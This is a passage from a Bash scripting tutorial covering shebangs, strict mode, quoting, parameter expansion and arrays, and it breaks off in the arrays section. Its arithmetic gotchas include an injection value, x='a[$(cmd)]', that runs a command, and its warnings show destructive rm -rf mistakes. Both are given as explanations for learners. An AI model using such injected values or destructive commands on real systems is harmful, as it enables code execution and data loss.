# The "Pro Enough" Guide to Bash Scripting

**By Sam Posten, ProEnough LLC** · [proenough.com](https://proenough.com) · Edition 1.0 (December 2026) · Free under [CC BY-SA 4.0](https://creativecommons.org/licenses/by-sa/4.0/)

Welcome! If you've ever typed the same five commands three days in a row, you already understand why shell scripts exist. A script is just those commands written down once, so the computer can do the boring part forever. Every build pipeline, every server you'll ever log into and every Docker image you'll ever debug has a little Bash holding it together somewhere.

Here's the uncomfortable truth, though: Bash is easy to start and surprisingly easy to get *wrong*. A script that works perfectly on your laptop can delete the wrong folder when a filename has a space in it, keep going after a step failed, or quietly do nothing at 2 a.m. under cron. Most "Bash is terrible" stories are really "nobody told me about quoting" stories.

You don't need to memorize the 180-page Bash manual. You need to be **Pro Enough**: able to write a script that handles spaces, fails loudly, cleans up after itself, passes ShellCheck, and that a teammate can read six months from now. You also need to know when to stop and reach for Python instead. That's the whole goal of this guide.

It's laid out in five parts. **Part 1** covers why scripts exist, where Bash came from and the anatomy of a script file. **Part 2** is the core language: variables, quoting (the big one), expansions, arrays, tests, loops and functions. **Part 3** is the everyday toolbelt: redirection, pipes, arguments, traps, background jobs and the text tools you'll call from scripts. **Part 4** builds one real, production-grade backup tool step by step. **Part 5** covers debugging, testing, portability, security, scheduling, style and a "something broke" playbook. The appendices hold a cheat sheet, a glossary and where to learn more.

*Last updated: December 2026. Bash itself changes slowly, but distro defaults, macOS's bundled tools and helper tools like ShellCheck, `jq`, `yq` and bats-core keep moving, so double-check versions on your own machine.*

---

## Part 1: Foundations

### 1. Why Script? (And When to Stop and Use Python)

A shell script is a text file full of the same commands you'd type at a prompt, plus a little glue: variables, `if`, loops and functions. The shell reads it top to bottom and runs each line. That's it. No compiler, no project setup, no dependencies beyond the tools already on the machine.

That simplicity is the superpower. Bash is the **glue language of Unix**: it's best at gluing *other programs* together. `tar`, `rsync`, `git`, `docker`, `curl`, `jq`, `systemctl` already do the hard work; Bash decides which one to run, in what order, with what arguments, and what to do when one of them fails.

#### What Bash Is Great At
- **Automating things you'd type anyway:** build steps, deploys, backups, "set up my laptop" scripts.
- **Running everywhere with zero install:** virtually every Linux server, CI runner and container base image (except the slimmest) has Bash or at least a POSIX `sh`.
- **Wiring tools together with pipes:** turning five single-purpose programs into one workflow.
- **CI/CD steps and container entrypoints:** most `run:` blocks in GitHub Actions and most `entrypoint.sh` files are Bash.

#### When to Stop and Use Python (or Go)
Bash's weakness is everything that *isn't* running programs. It has no real data structures beyond flat arrays, no floating-point math, clumsy error handling, and quoting rules that punish every shortcut. Here's an honest checklist. If you tick two or more boxes, reach for Python:

| Warning sign | Why Bash struggles |
| :--- | :--- |
| The script passes 150–200 lines and keeps growing | Bash has no modules, types or real error objects; big scripts get fragile fast |
| You're parsing or building JSON, YAML or CSV beyond simple lookups | `jq` helps, but nested data structures fight you at every step |
| You need floating-point math, dates across time zones, or real string processing | Bash only does integer math; everything else means calling out to other tools |
| You need nested data (a list of dictionaries, a map of lists) | Bash arrays are flat; associative arrays can't hold arrays |
| It must run on Windows without WSL | Bash isn't native there |
| It needs proper unit tests, libraries or an HTTP API | Python's standard library and ecosystem are simply better tools for this |

**The Pro Enough Rule:** Bash for *orchestrating commands*; Python for *processing data*. A 40-line deploy script is perfect Bash. A 600-line Bash "application" with hand-rolled JSON parsing is a cry for help.

> [!TIP]
> **Not sure?** Start in Bash. The moment you write a second nested loop over parsed text, or you Google "bash floating point", that's your sign to port it. Porting a short script is cheap; porting a long one is a project.

> **Try It Yourself (2 mins):** Find out how much Bash is already holding your machine together:
> ```bash
> file /usr/bin/* | grep -c 'shell script'      # how many "programs" are really scripts?
> file /usr/bin/* | grep 'shell script' | head   # a few of them by name
> ```

---

### 2. The 90-Second History: Bourne, Bash, POSIX and Friends

You'll see `#!/bin/sh` in one file, `#!/bin/bash` in another and `#!/usr/bin/env bash` in a third, and people argue about it. The history explains why.

#### The Origin Story
1. **1979: the Bourne shell.** Stephen Bourne at Bell Labs wrote the shell that shipped with Version 7 Unix. It's called `sh`, and it introduced most of what scripts still use: variables, `if`/`then`/`fi`, `case`/`esac`, `for` loops, and the `$?` exit code. (Yes, `fi` and `esac` are just `if` and `case` spelled backwards. Programmers in 1979 had a sense of humor too.)
2. **The 1980s: forks and features.** The C shell (`csh`) and the Korn shell (`ksh`, David Korn, 1983) added history, job control and better scripting. Every Unix vendor shipped a slightly different shell.
3. **1989: Bash.** The GNU project needed a free shell that was compatible with `sh` for its free Unix-like system. Brian Fox wrote the **Bourne-Again SHell** (the pun is the whole name), and Chet Ramey has maintained it for most of its life since. When Linux arrived in 1991 paired with GNU tools, Bash became the default shell of the Linux world.
4. **1992: POSIX `sh`.** The POSIX standard wrote down what a portable `sh` must support, which is roughly the Bourne shell plus some Korn shell ideas. "POSIX sh" is a *specification*, not a program.
5. **2006–2011: `dash`.** Ubuntu and then Debian made `/bin/sh` point to **dash**, a small, fast, strictly-POSIX shell, because boot scripts ran noticeably faster. Bash is still the login shell; it's just not what `/bin/sh` means there.
6. **2019: macOS switches to zsh.** Apple shipped Bash 3.2 for years and never upgraded it, because later Bash versions moved to the GPLv3 license. In macOS Catalina (2019), the default login shell became **zsh**. The ancient Bash 3.2 from 2007 is *still* on every Mac at `/bin/bash`.

Today, the current major release is **Bash 5.3** (July 2025), and most Linux distros ship some 5.x release.

```mermaid
flowchart LR
  A["1979: Bourne shell (sh)"] --> B["1983: Korn shell (ksh)"]
  A --> C["1989: Bash for GNU"]
  B --> D["1992: POSIX sh standard"]
  C --> E["Linux default shell"]
  D --> F["dash: /bin/sh on Debian and Ubuntu"]
  C --> G["macOS: Bash 3.2 frozen at /bin/bash"]
  G --> H["2019: zsh is the macOS default"]
```

#### What This Means for You

| Shell | Where you'll meet it | Script for it when… |
| :--- | :--- | :--- |
| **Bash 5.x** | Linux servers, CI runners, most Docker images | Almost always. This guide's default. |
| **POSIX `sh` (dash, BusyBox `ash`)** | `/bin/sh` on Debian/Ubuntu, Alpine containers, tiny embedded systems | The script must run where Bash isn't installed (Section 35). |
| **Bash 3.2** | `/bin/bash` on every Mac | You must support stock macOS without Homebrew (Section 35). |
| **zsh** | Your Mac's interactive shell | Rarely for scripts. Use it for your prompt; write scripts in Bash. |

> [!NOTE]
> **Running zsh on your Mac is fine.** Your interactive shell and your script's shell are separate. A script that starts with `#!/usr/bin/env bash` runs in Bash no matter what you type commands into. (Install a modern Bash with `brew install bash`, Section 35.)

---

### 3. Shell Recap in Five Minutes

This guide assumes you can already move around a terminal. *The "Pro Enough" New User's Guide to Linux* covers the interactive basics in depth (shells in Section 9, permissions in Section 11, pipes and redirection in Section 13, environment variables and `~/.bashrc` in Section 15). Here's the 60-second refresher of what we'll build on.

```bash
pwd                         # Where am I?
ls -la                      # What's here (including hidden files)?
cd ~/projects               # Go somewhere (~ is your home directory)
cat notes.txt | grep todo   # Pipe one command's output into another
ls > files.txt              # Redirect output into a file (overwrites)
make && ./run-tests         # Run the second only if the first succeeded
echo $?                     # Exit code of the last command (0 = success)
man bash                    # The full manual (press / to search, q to quit)
help read                   # Short help for a Bash *builtin* like read
type cd ls                  # Is it a builtin, an alias, or a program on disk?
```

#### Builtins vs. Programs
That last line matters for scripting. Some commands (`cd`, `echo`, `read`, `export`, `test`, `[[`) are **builtins**: part of Bash itself, running inside the shell process. Others (`ls`, `grep`, `tar`) are separate **programs** on disk that Bash has to find on your `PATH` and start as a new process. Builtins are faster, behave the same on every machine with the same Bash version, and are documented with `help` instead of `man`. External programs differ between Linux (GNU) and macOS (BSD), which we'll deal with in Section 35.

#### Interactive Shell vs. Script
When you type in a terminal, Bash is **interactive**: it reads `~/.bashrc`, expands your aliases, shows a prompt and keeps history. When it runs a script, it's **non-interactive**: no `~/.bashrc`, no aliases, no prompt. That's a feature. A script shouldn't depend on how *you* configured your terminal, because it will run on machines and accounts that aren't yours.

> **Try It Yourself (1 min):**
> ```bash
> type echo printf read ls grep [[ 
> help | head -n 20      # The list of Bash builtins
> echo "$BASH_VERSION"   # Which Bash is this?
> ```

---

### 4. Anatomy of a Script: Shebang, `chmod +x` and `PATH`

A script that "works when I run `bash script.sh`" but not "when I run `./script.sh`" is the first wall most people hit. Three small things fix it forever.

#### Your First Script
Create `hello.sh`:

```bash
#!/usr/bin/env bash
# hello.sh: greet someone. Usage: ./hello.sh [name]
set -euo pipefail

name=${1:-world}
echo "Hello, $name! You're running Bash $BASH_VERSION."
```

Then make it executable and run it:

```bash
chmod +x hello.sh     # Give it the execute permission (Linux guide, Section 11)
./hello.sh            # -> Hello, world! You're running Bash 5.3...
./hello.sh Sam        # -> Hello, Sam! ...
```

#### The Shebang Line
The first line, `#!/usr/bin/env bash`, is the **shebang** (from "hash-bang", `#!`). When you run `./hello.sh`, the *kernel* (not your shell) opens the file, sees `#!`, and runs the program named on that line with your script's path as an argument. So `./hello.sh Sam` really becomes `/usr/bin/env bash ./hello.sh Sam`.

```mermaid
sequenceDiagram
  participant You as You (terminal)
  participant K as Kernel
  participant E as /usr/bin/env
  participant B as bash
  You->>K: run ./hello.sh Sam
  K->>K: read first line, find "#!/usr/bin/env bash"
  K->>E: start env with "bash ./hello.sh Sam"
  E->>B: search PATH for bash, start it
  B->>B: read hello.sh line by line
  B-->>You: Hello, Sam!
```

**`#!/bin/bash` or `#!/usr/bin/env bash`?**
- `#!/bin/bash` hardcodes the path. It's fine on Linux, but on a Mac it always gets the ancient 3.2, and on NixOS or some BSDs `/bin/bash` doesn't exist at all.
- `#!/usr/bin/env bash` asks `env` to find the first `bash` on your `PATH`. On a Mac with Homebrew, that's the modern one. This is the most common choice today and the one this guide uses.
- `#!/bin/sh` promises the script is **POSIX-only**. Don't put Bash features behind a `#!/bin/sh` line: on Ubuntu, that runs dash, and your `[[ ]]` and arrays will blow up.

The trade-off with `env` is that it trusts `PATH`, which matters for scripts run as root (Section 36), and older systems can't pass extra flags on the shebang line (`#!/usr/bin/env bash -e` doesn't work portably). Put `set` options on their own line instead, as above.

#### Three Ways to Run a Script

| Command | What happens | Needs `chmod +x`? |
| :--- | :--- | :--- |
| `./hello.sh` | Kernel reads the shebang, starts a new interpreter | Yes |
| `bash hello.sh` | Starts Bash explicitly; the shebang is just a comment | No |
| `source hello.sh` (or `. hello.sh`) | Runs it *inside your current shell*: its variables, `cd` and `exit` affect you | No |

Use `source` only for files *meant* to change your current shell, like `~/.bashrc` or a project's `activate` script. If you `source` a script that calls `exit`, it closes your terminal. Ask me how I know.

#### Putting Your Scripts on `PATH`
When you type `hello.sh` without `./`, Bash searches each directory listed in `$PATH`, left to right. The current directory is deliberately *not* on `PATH` (otherwise a malicious file called `ls` in a downloaded folder could hijack you). Make a personal bin folder:

```bash
mkdir -p ~/.local/bin
mv hello.sh ~/.local/bin/hello         # Drop the .sh: users don't care what language it is
echo 'export PATH="$HOME/.local/bin:$PATH"' >> ~/.bashrc   # many distros already do this
source ~/.bashrc
hello Sam
```

> **Try It Yourself (3 mins):** Build `hello.sh` above. Run it all three ways. Then run `bash -c 'echo $0'` and compare with `./hello.sh` after adding `echo "I am $0"`. Finally, change the shebang to `#!/bin/sh`, add `[[ 1 == 1 ]] && echo bash-only` and run it on a Debian or Ubuntu machine (or `docker run --rm -v "$PWD":/w debian:stable sh -c /w/hello.sh`) to watch dash refuse.

---

### 5. The Strict-Mode Header: `set -euo pipefail` (and Its Real Caveats)

By default, Bash is *very* forgiving. A command fails? It shrugs and runs the next line. A variable is misspelled? It quietly becomes an empty string. That's how a script with `cd "$BUILD_DIR"` followed by `rm -rf *` ends up deleting the wrong directory when `BUILD_DIR` was never set.

Most professional scripts start with three options that make Bash fail loudly instead:

```bash
#!/usr/bin/env bash
set -euo pipefail
```

| Option | Long name | What it does |
| :--- | :--- | :--- |
| `-e` | `errexit` | Exit immediately when a command fails (non-zero exit code) |
| `-u` | `nounset` | Treat using an unset variable as an error, instead of an empty string |
| `-o pipefail` | `pipefail` | A pipeline fails if *any* command in it fails, not just the last one |

Together they turn "keeps going in a broken state" into "stops at the first problem with an error message." Think of them as the seatbelt, not the airbag: they save you in the common crash, but they don't make reckless driving safe.

#### Caveat 1: `set -e` Has Surprising Holes
`-e` is deliberately ignored in many places, because the shell assumes you're *checking* the result:

```bash
set -e
if grep -q foo file.txt; then ...; fi   # A failing grep here is fine: it's a test
false || echo "handled"                 # Failures on the left of || or && are fine
! false                                 # Negated commands never trigger -e

check() { false; echo "still running!"; }
if check; then echo "ok"; fi            # PRINTS "still running!" -e is OFF inside
                                        # any function called as a condition
```

That last one bites real scripts: a function called from an `if`, `&&`, `||` or `while` condition runs with `-e` effectively disabled for its entire body.

#### Caveat 2: Some "Failures" Aren't Failures
Plenty of commands return non-zero for perfectly normal reasons, and `-e` will kill your script for them:

```bash
count=0
((count++))           # DIES (Bash 4.1+): ((...)) returns 1 when the result is 0,
                      # and count++ evaluates to the OLD value, 0
count=$((count + 1))  # Safe: an assignment always succeeds

matches=$(grep -c TODO notes.txt)   # DIES when there are zero matches (grep exits 1)
matches=$(grep -c TODO notes.txt || true)   # Explicitly OK with "none found"
```

#### Caveat 3: `local` and Command Substitution Hide Errors
```bash
f() {
  local out=$(false)    # Does NOT exit: the exit code is local's (0), not false's
  local out2            # Do this instead: declare first...
  out2=$(false)         # ...then assign; now -e sees the failure
}
```
Also, errors *inside* a `$(...)` don't stop the outer script unless the assignment itself fails as above (Bash 4.4+ adds `shopt -s inherit_errexit` to make `-e` apply inside command substitutions too).

#### Caveat 4: `pipefail` and Early Exits
With `pipefail`, a pipeline whose reader quits early can "fail" for no real reason:

```bash
set -o pipefail
generate_big_report | head -n 5   # head exits after 5 lines; the writer gets SIGPIPE (exit 141)
```

If you see mysterious exit code 141, that's it. Fix it by not piping into `head` from a huge producer, or by tolerating that specific case.

#### Caveat 5: `-u` and Optional Values
`-u` makes every optional variable explicit, which is good, but you need the right syntax:

```bash
echo "Hello, ${1:-world}"          # Default if $1 is unset or empty
if [[ -n ${DEBUG:-} ]]; then ...   # "Treat unset as empty" for optional env vars
```

#### So Should You Use It?
Yes. Every script in this guide does. Just know it's a safety net with holes, not a guarantee. Check the important things explicitly (`cd "$dir" || exit 1` reads better than trusting `-e` anyway), and add an `ERR` trap (Section 20) so failures print *where* they happened. Many people also add `-E` (`set -Eeuo pipefail`) so that `ERR` traps fire inside functions too.

#### What About `IFS`?
`IFS`, the **Internal Field Separator**, is the list of characters Bash uses to split unquoted text into words. By default it's space, tab and newline. You'll see a popular "unofficial strict mode" that adds `IFS=$'\n\t'` to the header, so that spaces stop splitting words.

The Pro Enough take: **don't change `IFS` globally; quote your variables instead** (Section 7). Changing it script-wide surprises every reader and every function you paste in. Where you *do* want custom splitting, set it for exactly one command:

```bash
IFS=, read -r name email role <<< "sam,sam@example.com,admin"   # IFS only applies to this read
IFS= read -r line                                               # Empty IFS: keep leading/trailing spaces
```

> [!WARNING]
> **`set -e` doesn't make `rm` safe.** Guard destructive commands directly: `rm -rf -- "${BUILD_DIR:?BUILD_DIR is not set}"/*` aborts with a message if the variable is empty, instead of turning into `rm -rf /*`.

> **Try It Yourself (3 mins):** Save this as `strict.sh` and run it with and without the `set` line:
> ```bash
> #!/usr/bin/env bash
> set -euo pipefail
> echo "start"
> cat /no/such/file | wc -l
> echo "Hello $NAMEE"      # typo on purpose
> echo "end"
> ```
> Without strict mode, it prints `start`, an error, `0`, `Hello ` and `end`, happily. With it, it stops at the failed pipeline.

---

## Part 2: The Core Language

This part is the language itself. If you only read one section of this entire guide, make it Section 7 on quoting. Nearly every Bash horror story you'll ever hear comes back to it.

### 6. Variables and the Environment

A Bash variable is a name pointing at a string. That's mostly it: Bash doesn't have numbers, booleans or objects in the way other languages do. Everything is text until something (like `$(( ))` arithmetic) decides to treat it as a number.

```bash
name="Sam"              # NO spaces around =   (name = "Sam" runs a command called "name")
greeting="Hello, $name"
echo "$greeting"        # -> Hello, Sam
echo "${name}s laptop"  # Braces mark where the name ends -> Sams laptop
readonly MAX_RETRIES=5  # A constant: assigning again is an error
unset greeting          # Delete a variable
```

**The no-spaces rule** trips up everyone coming from another language. `name = "Sam"` tells Bash to run a command named `name` with the arguments `=` and `Sam`.

#### Shell Variables vs. Environment Variables
A plain variable lives only in the current shell. `export` marks it to be copied into the **environment** of every program the script starts, which is how you pass settings down to child processes:

```bash
color=blue                  # Only this shell sees it
export API_URL="https://api.example.com"   # Child processes see it too
bash -c 'echo "color=$color api=$API_URL"' # -> color= api=https://api.example.com

DEBUG=1 ./build.sh          # Set a variable for ONE command only
```

The environment is copied *downwards* only. A child process (including a script you run with `./`) can never change its parent's variables. That's why `cd` inside a script doesn't move your terminal, and why `source` exists.

#### Naming Conventions
- `UPPER_CASE` for exported environment variables and constants (`PATH`, `HOME`, `API_URL`, `MAX_RETRIES`).
- `lower_case` for everything local to your script (`backup_dir`, `count`).

This isn't just style. Bash and the system already use dozens of uppercase names (`PATH`, `HOME`, `USER`, `IFS`, `PWD`, `SECONDS`, `RANDOM`, `HOSTNAME`). Name your variable `PATH` and you've just broken every command after it.

#### Special Variables You'll Use Constantly

| Variable | Meaning |
| :--- | :--- |
| `$0` | The script's name as it was called |
| `$1`, `$2` … `${10}` | Positional arguments (braces needed from 10 up) |
| `$#` | Number of arguments |
| `"$@"` | All arguments, each kept separate (Section 18) |
| `$?` | Exit code of the last command |
| `$$` | Process ID (PID) of the current shell |
| `$!` | PID of the last background job |
| `$PWD`, `$HOME`, `$USER` | Current directory, home directory, user name |
| `$SECONDS` | Seconds since the script started (great for timing) |
| `$RANDOM` | A random integer 0–32767 (not for security!) |
| `$LINENO`, `$FUNCNAME`, `$BASH_SOURCE` | Where you are in the code (Section 33) |

#### `declare` Attributes
`declare` (and its alias `local` inside functions) can attach attributes:

```bash
declare -i n=5      # Integer: assignments are evaluated as arithmetic (n="2+3" -> 5)
declare -r PI=3     # Read-only (same as readonly)
declare -x LANG     # Export (same as export)
declare -a list     # Indexed array (Section 10)
declare -A map      # Associative array (Bash 4+)
declare -p n list   # Print a variable's definition: priceless for debugging
```

> **Try It Yourself (2 mins):**
> ```bash
> x=outer; bash -c 'echo "child sees: [$x]"'          # empty
> export x; bash -c 'echo "child sees: [$x]"'         # outer
> bash -c 'y=from-child'; echo "parent sees: [${y:-}]" # empty: children can't push values up
> declare -p HOME BASH_VERSINFO
> ```

---

### 7. Quoting: The Single Most Important Topic

If Bash had one rule printed on the box, it would be this: **always put double quotes around variable expansions: `"$var"`, `"$@"`, `"$(cmd)"`**. This section explains why, because once you *see* what happens to unquoted text, you'll never forget.

#### What Bash Does to an Unquoted `$var`
When Bash expands an unquoted variable, it doesn't just paste the value in. It runs the value through two more steps:

1. **Word splitting:** the value is chopped into separate words at every space, tab and newline (the characters in `IFS`).
2. **Globbing (pathname expansion):** each word that contains `*`, `?` or `[` is treated as a filename pattern and replaced by matching files.

Watch it happen. `printf '[%s]\n'` prints each argument it receives on its own line, in brackets, so you can see exactly how many arguments arrived:

```bash
file="My Report.pdf"
printf '[%s]\n' $file      # Unquoted:
# [My]
# [Report.pdf]             <- TWO arguments. rm $file would try to delete two files.

printf '[%s]\n' "$file"    # Quoted:
# [My Report.pdf]          <- ONE argument, exactly as stored.

pattern="*"
echo $pattern              # Prints every file in the current folder!
echo "$pattern"            # Prints *
```

Now imagine `rm -rf $dir/build` when `dir` is `"/home/sam/my project"`. Unquoted, that becomes `rm -rf /home/sam/my project/build`: two arguments, and the first one is your *entire* `my` folder if it exists. Quoted, it's one path. This isn't hypothetical; it's one of the most common ways scripts destroy data.

#### The Order Bash Expands Things
Every command line goes through the same pipeline before anything runs. Quoting decides which steps apply:

```mermaid
flowchart TD
  A["Command line as typed"] --> B["Brace expansion: {a,b} and {1..5}"]
  B --> C["Tilde expansion: ~ to /home/sam"]
  C --> D["Parameter, arithmetic and command substitution: $var, $((1+1)), $(date)"]
  D --> E["Word splitting on IFS (UNQUOTED results only)"]
  E --> F["Globbing: *, ?, [abc] (UNQUOTED results only)"]
  F --> G["Quote removal"]
  G --> H["Run the command with the final list of arguments"]
```

Double quotes let step D happen (your variable *is* expanded) but switch off steps E and F. That's exactly what you want 99% of the time.

#### The Three Kinds of Quotes

| Syntax | Name | `$var` expanded? | Use for |
| :--- | :--- | :--- | :--- |
| `"..."` | Double quotes | Yes (also `$(...)`, `$((...))`, `\`) | Almost everything with variables |
| `'...'` | Single quotes | No, everything is literal | Fixed strings, regexes, `awk`/`jq` programs |
| `$'...'` | ANSI-C quotes | No, but `\n`, `\t`, `\e` become real characters | Tabs, newlines, escape codes |

```bash
echo "Home is $HOME"          # Home is /home/sam
echo 'Home is $HOME'          # Home is $HOME
echo $'line one\nline two'    # Two lines
echo 'It'\''s'                # It's   (end quote, escaped ', reopen quote)
echo "She said \"hi\""        # She said "hi"
```

Quotes nest naturally inside `$(...)`, which surprises people:

```bash
dir="$(dirname "$file")"      # Correct: the inner quotes belong to the inner command
```

#### When It's Safe *Not* to Quote
There are a few places where Bash doesn't split or glob, so quotes are optional:

- The right-hand side of a plain assignment: `copy=$file` is safe (but quoting doesn't hurt).
- Inside `[[ ... ]]` on the left side: `[[ -n $var ]]` is safe. (On the right of `==`, quote it if you want a literal match instead of a pattern; Section 11.)
- Inside `$(( ... ))` arithmetic and `case $var in`.

And a few places where you *want* splitting or globbing, on purpose, with a comment saying so. Everywhere else: quote. When in doubt, quote. ShellCheck (Section 33) will remind you anyway; its most famous warning, SC2086, is "Double quote to prevent globbing and word splitting."

#### `"$@"`: The Most Important Two Characters
`"$@"` expands to all the script's arguments, *each one kept as a separate, intact word*. It's the only correct way to pass arguments along:

```bash
#!/usr/bin/env bash
# wrapper.sh: forward every argument, exactly, to another program
exec rsync --archive --human-readable "$@"
```

Call it as `./wrapper.sh "My Photos/" backup:/photos/` and `rsync` receives exactly two arguments. With unquoted `$@` or `$*`, "My Photos/" would split into two.

> [!IMPORTANT]
> **The Pro Enough Quoting Rule:** quote every `$` expansion unless you can say out loud *why* you want word splitting or globbing there. "I forgot" and "it worked on my machine" don't count.

> **Try It Yourself (3 mins):** Make a safe playground and feel the difference:
> ```bash
> mkdir -p /tmp/quotes && cd /tmp/quotes && touch "a b.txt" c.txt
> f="a b.txt"
> ls $f        # two errors: a and b.txt not found
> ls "$f"      # works
> star='*'; echo $star "$star"
> for x in $(ls); do echo "[$x]"; done   # Watch "a b.txt" break in two
> for x in *;     do echo "[$x]"; done   # Globs keep names intact
> ```

---

### 8. Command Substitution and Arithmetic

Two expansions do most of the real work in scripts: grabbing a command's output into a variable, and doing math.

#### Command Substitution: `$(...)`
`$(command)` runs the command and replaces itself with the command's standard output, with trailing newlines removed:

```bash
today="$(date +%F)"                  # 2026-12-03
kernel="$(uname -r)"
files_changed="$(git diff --name-only | wc -l)"
echo "Backup for $(hostname) on $today"
```

You'll see the old backtick form, `` `date` ``, in older scripts. It works, but it can't nest cleanly and it's easy to misread. Always write `$(...)`.

A few things to know:
- It runs in a **subshell** (a copy of the shell), so variables set inside it don't come back out (Section 17).
- Trailing newlines are stripped, which is usually what you want, but means `$(printf 'x\n\n')` is just `x`.
- **Capture the exit code properly** when you need it:

```bash
if ! output="$(make 2>&1)"; then
  echo "Build failed:" >&2
  echo "$output" >&2
  exit 1
fi
```

That pattern, `if ! var="$(cmd)"; then`, is one of the most useful in all of Bash: it captures output *and* checks success in one line, and it works under `set -e`.

#### Arithmetic: `$(( ... ))` and `(( ... ))`
Bash does **integer** math only. Inside double parentheses, you can write normal-looking expressions, and you don't need `$` on variable names:

```bash
a=7 b=2
echo $(( a + b ))      # 9
echo $(( a / b ))      # 3     (integer division, no decimals!)
echo $(( a % b ))      # 1     (remainder)
echo $(( a ** b ))     # 49    (power)
total=$(( total + 1 )) # The safe way to increment under set -e

(( a > b )) && echo "a is bigger"         # (( )) as a TEST: exit 0 if non-zero result
if (( retries >= MAX_RETRIES )); then echo "giving up"; fi
```

Two forms, two jobs:
- `$(( expr ))` **produces a value** you can use: `n=$(( n * 2 ))`.
- `(( expr ))` **is a command** that succeeds if the result is non-zero. Use it in `if` and `while`.

#### Gotchas
- **No floats.** `echo $(( 10 / 3 ))` is `3`. For decimals, call out: `awk 'BEGIN { printf "%.2f\n", 10/3 }'` or `echo 'scale=2; 10/3' | bc`. If you need lots of this, it's Python time (Section 1).
- **Leading zeros mean octal.** `$(( 08 + 1 ))` is an *error* ("value too great for base") because `08` looks like octal. This bites when you do math on `date +%m` or `date +%H`. Force base 10 with `$(( 10#$month + 1 ))`.
- **Non-numbers are evaluated as expressions, not rejected.** Without `set -u`, `x=hello; echo $(( x + 1 ))` treats `hello` as an unset variable (`0`) and prints `1`; with `set -u`, it aborts with `hello: unbound variable`. Worse, untrusted input like `x='a[$(cmd)]'` actually **executes `cmd`** inside `$(( ))`, `(( ))`, `[[ -eq ]]`, or `declare -i`. Always validate numbers with a regex before putting them in arithmetic (Section 11, Section 36).

> **Try It Yourself (2 mins):**
> ```bash
> start=$SECONDS; sleep 2; echo "took $(( SECONDS - start ))s"
> echo $(( 2**10 )) $(( 17 / 5 )) $(( 17 % 5 ))
> m=08; echo $(( 10#$m + 1 ))
> echo "$(( $(ls /etc | wc -l) * 2 )) is twice the files in /etc"
> ```

---

### 9. Parameter Expansion: The Swiss Army Knife

Parameter expansion is the `${...}` syntax, and it's where Bash quietly becomes useful. You can set defaults, require values, slice strings and strip file extensions without starting a single extra process. It's faster than calling `sed` or `basename`, and it works the same on every machine.

#### Defaults and Required Values

| Syntax | Meaning |
| :--- | :--- |
| `${var:-default}` | Use `default` if `var` is unset **or empty** (doesn't change `var`) |
| `${var-default}` | Use `default` only if `var` is unset (empty counts as set) |
| `${var:=default}` | Like `:-`, but also *assigns* `default` to `var` |
| `${var:?message}` | Exit the script with `message` if `var` is unset or empty |
| `${var:+alt}` | Use `alt` only if `var` is set and non-empty, otherwise nothing |

```bash
port="${PORT:-8080}"                            # Env var with a fallback
: "${DEPLOY_ENV:?set DEPLOY_ENV to staging or prod}"   # Required; exits with that message
curl ${PROXY:+--proxy "$PROXY"} https://api.example.com/status
```

That middle line uses `:`, the "do nothing" builtin, just so the expansion gets evaluated. It's the idiomatic way to say "these variables must be set" at the top of a script. (The last line is one of those rare *deliberate* unquoted expansions: when `PROXY` is empty, it vanishes entirely; when set, it becomes the two `--proxy` arguments. Don't pass secrets like API tokens on the command line though—read them from a file instead, Section 36—and for anything fancier, build an array, Section 10.)

#### Length and Substrings
```bash
s="pro-enough-guide"
echo "${#s}"        # 16       length
echo "${s:4}"       # enough-guide   from offset 4 to the end
echo "${s:4:6}"     # enough   6 characters starting at offset 4
echo "${s: -5}"     # guide    last 5 (note the SPACE before -5)
```

#### Pattern Removal: `#`, `##`, `%`, `%%`
These chop a glob pattern off the front (`#`) or back (`%`) of a value. One symbol removes the *shortest* match, two removes the *longest*. A handy memory trick: on a US keyboard, `#` is to the left of `$` (front), and `%` is to the right (back).

```bash
path="/var/backups/site-2026-12-03.tar.gz"

echo "${path##*/}"     # site-2026-12-03.tar.gz   (longest */ from front = basename)
echo "${path%/*}"      # /var/backups             (shortest /* from back = dirname)
echo "${path%.gz}"     # /var/backups/site-2026-12-03.tar
echo "${path%%.*}"     # /var/backups/site-2026-12-03   (longest .* from back)
file="${path##*/}"
echo "${file#site-}"   # 2026-12-03.tar.gz        (strip a known prefix)
```

| Want | Expansion | Same as |
| :--- | :--- | :--- |
| Filename from a path | `${p##*/}` | `basename "$p"` |
| Folder from a path | `${p%/*}` | `dirname "$p"` (mostly) |
| Drop the last extension | `${f%.*}` | `report.tar.gz` → `report.tar` |
| Drop all extensions | `${f%%.*}` | `report.tar.gz` → `report` |
| Just the extension | `${f##*.}` | `report.tar.gz` → `gz` |

#### Search and Replace
```bash
msg="the cat sat on the cat mat"
echo "${msg/cat/dog}"     # the dog sat on the cat mat   (first match)
echo "${msg//cat/dog}"    # the dog sat on the dog mat   (all matches)
echo "${msg/#the/A}"      # A cat sat on ...             (only at the start)
echo "${msg/%mat/rug}"    # ... cat rug                  (only at the end)
name="my cool file.txt"
echo "${name// /_}"       # my_cool_file.txt
```

#### Case Conversion (Bash 4+)
```bash
env="Production"
echo "${env,,}"    # production   (all lowercase)
echo "${env^^}"    # PRODUCTION   (all uppercase)
echo "${env^}"     # Production   (first letter uppercase)
```

These don't exist in Bash 3.2 (stock macOS); there, use `tr '[:upper:]' '[:lower:]'` (Section 35).

#### Indirection
`${!name}` expands the variable *whose name is stored in* `name`. Handy for "look up the setting called `$env_PORT`" patterns, though arrays and namerefs (Section 14) are usually clearer:

```bash
prod_url="https://example.com"; env=prod
var="${env}_url"
echo "${!var}"     # https://example.com
```

> **Try It Yourself (3 mins):** Without calling `basename`, `dirname` or `sed`, take `f=/home/sam/photos/IMG_0042.JPEG` and print: `IMG_0042.JPEG`, `/home/sam/photos`, `IMG_0042`, `jpeg` (lowercase; Bash 4+) and `IMG_0042.jpg`.
> ```bash
> f=/home/sam/photos/IMG_0042.JPEG
> b="${f##*/}"; echo "$b" "${f%/*}" "${b%.*}"
> ext="${b##*.}"; echo "${ext,,}" "${b%.*}.jpg"
> ```

---

### 10. Arrays and Associative Arrays

The moment you need a list of filenames, or command arguments that might contain spaces, you need an array. Strings with spaces in them are not lists; they're accidents waiting to happen.

#### Indexed Arrays
```bash
fruits=(apple "dragon fruit" cherry)   # Three elements; quotes keep "dragon fruit" whole
fruits+=(banana)                       # Append
echo "${fruits[0]}"                    # apple        (indexes start at 0)
echo "${fruits[1]}"                    # dragon fruit
echo "${#fruits[@]}"                   # 4            (number of elements)
echo "${fruits[@]:1:2}"                # dragon fruit cherry   (a slice)
echo "${!fruits[@]}"                   # 0 1 2 3      (the indexes)
unset 'fruits[2]'                      # Remove cherry (indexes don't renumber!)

